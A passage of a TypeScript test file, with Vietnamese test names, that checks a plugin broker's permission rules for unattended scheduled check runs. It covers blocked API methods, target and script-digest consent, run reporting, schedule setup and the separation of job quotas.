    expect(blocked).toEqual(expect.arrayContaining(['hosts.exec', 'hosts.pick', 'hosts.list', 'db.pick', 'ai.ask', 'ai.openChat', 'files.save', 'ui.notify', 'ui.copy', 'terminal.subscribe', 'terminal.insert', 'hosts.proposeAdd']))
    for (const m of blocked) expect(await t.check(m), m).toMatchObject({ error: { code: 'unattended' } })
    expect(t.jobs).toHaveLength(0)
  })

  test('chỉ đúng mục tiêu, đúng loại mục tiêu, đúng script của phép kiểm', async () => {
    const t = checkSetup()
    // app-01 đã được cấp cho plugin ở tab, vẫn không dùng được trong lượt này
    expect(await t.check('hosts.runScript', { hostId: 'app-01', scriptId: 'df' })).toMatchObject({ error: { code: 'unattended' } })
    expect(await t.check('hosts.runScript', { hostId: 'app-02', scriptId: 'other' })).toMatchObject({ error: { code: 'unattended' } })
    expect(await t.check('db.runScript', { connectionId: 'c1', scriptId: 'orders', runId: 'r1' })).toMatchObject({ error: { code: 'unattended' } })
    expect(t.jobs).toHaveLength(0)
    const d = checkSetup({ kind: 'db', id: 'c1', label: 'db-01' })
    expect(await d.check('db.runScript', { connectionId: 'c2', scriptId: 'orders', runId: 'r1' })).toMatchObject({ error: { code: 'unattended' } })
    expect(await d.check('db.runScript', { connectionId: 'c1', scriptId: 'orders', runId: 'r1' })).toMatchObject({ ok: true, value: { connected: false } })
    expect(d.dbUnattended).toEqual([true])
    expect(d.done).toEqual(['1045'])
  })

  test('script đổi sau lúc đồng ý thì lượt kiểm cũng không chạy', async () => {
    const t = checkSetup()
    t.broker.setPlugins([checkPlugin({ scriptDigests: { df: 'f'.repeat(64), other: scriptDigest(DF), orders: scriptDigest(SQL) } })])
    expect(await t.check('hosts.runScript', { hostId: 'app-02', scriptId: 'df' })).toMatchObject({ error: { code: 'needs-consent' } })
  })

  test('report / fail chỉ nhận đúng lượt; ngoài lượt kiểm thì không có', async () => {
    const t = checkSetup()
    const signals = [{ key: 'disk_low', level: 'danger', title: 'Đĩa còn 4%' }]
    expect(await t.check('checks.report', { runId: 'chk_2', signals })).toMatchObject({ error: { code: 'not-found' } })
    expect(await t.check('checks.report', { runId: 'chk_1', signals })).toMatchObject({ ok: true })
    expect(await t.check('checks.fail', { runId: 'chk_1', message: 'df failed' })).toMatchObject({ ok: true })
    expect(t.reports).toEqual([[{ key: 'disk_low', level: 'danger', title: 'Đĩa còn 4%', detail: null }]])
    expect(t.fails).toEqual(['df failed'])
    expect(await t.call('checks.current')).toMatchObject({ ok: true, value: null })
    expect(await t.call('checks.report', { runId: 'chk_1', signals })).toMatchObject({ error: { code: 'not-found' } })
  })

  test('xem lịch của mình và nhờ app mở hộp đặt lịch: đúng host đã cấp, phải đang thao tác, một hộp một lúc', async () => {
    const asked: unknown[] = []
    let answer: (v: boolean) => void = () => undefined
    const mine = [{ checkId: 'disk', target: { kind: 'host' as const, id: 'app-01' }, everyMinutes: 15, enabled: true, ready: true, running: false, lastAttemptAt: 1, lastOkAt: 1, nextDueAt: 2, lastFailure: null }]
    const s = setup({
      schedules: { list: (id) => (id === 'disk-report' ? mine : []), setup: (req) => (asked.push(req), new Promise((r) => (answer = r))) },
      db: { list: () => [{ id: 'c1', label: 'db-01' }], pick: async () => null, run: async () => ({ connected: false, code: 'x' }) }
    })
    s.broker.setPlugins([checkPlugin()])
    expect(await s.call('checks.schedules')).toMatchObject({ ok: true, value: mine })
    expect(await s.call('checks.setup', { targetId: 'app-01' })).toMatchObject({ error: { code: 'needs-focus' } })
    expect(await s.call('checks.setup', { targetId: 'app-02' }, true)).toMatchObject({ error: { code: 'host-not-granted' } })
    expect(asked).toEqual([])
    const open = s.call('checks.setup', { targetId: 'app-01' }, true)
    expect(await s.call('checks.setup', { targetId: 'app-01' }, true)).toMatchObject({ error: { code: 'busy' } })
    answer(true)
    expect(await open).toMatchObject({ ok: true, value: true })
    const db = s.call('checks.setup', { targetId: 'c1' }, true)
    answer(false)
    expect(await db).toMatchObject({ ok: true, value: false })
    expect(asked).toEqual([
      { pluginId: 'disk-report', pluginName: 'Disk report', target: { kind: 'host', id: 'app-01', label: 'app-01' } },
      { pluginId: 'disk-report', pluginName: 'Disk report', target: { kind: 'db', id: 'c1', label: 'db-01' } }
    ])
    // Plugin không khai phép kiểm nào, hoặc app chưa nối phần lịch
    s.broker.setPlugins([plugin()])
    expect(await s.call('checks.setup', { targetId: 'app-01' }, true)).toMatchObject({ error: { code: 'invalid-params' } })
    expect(await setup().call('checks.schedules')).toMatchObject({ error: { code: 'unavailable' } })
  })

  test('việc của lượt kiểm và của tab tách nhau: hạn mức, huỷ, dừng', async () => {
    const t = checkSetup()
    for (let i = 0; i < EXEC_MAX_JOBS_PER_PLUGIN; i++) expect(await t.call('hosts.runScript', { hostId: 'app-01', scriptId: 'df' })).toMatchObject({ ok: true })
    const mine = (await t.check('hosts.runScript', { hostId: 'app-02', scriptId: 'df' })) as { ok: true; value: { jobId: string } }
    expect(mine.ok).toBe(true)
    expect(await t.call('hosts.cancel', { jobId: mine.value.jobId })).toMatchObject({ error: { code: 'not-found' } })
    t.broker.stopAttended('disk-report')
    expect(t.jobs.map((j) => j.stopped)).toEqual([true, true, true, true, false])
    t.broker.stopCheckRun('chk_1')
    expect(t.jobs[4]!.stopped).toBe(true)
  })
})
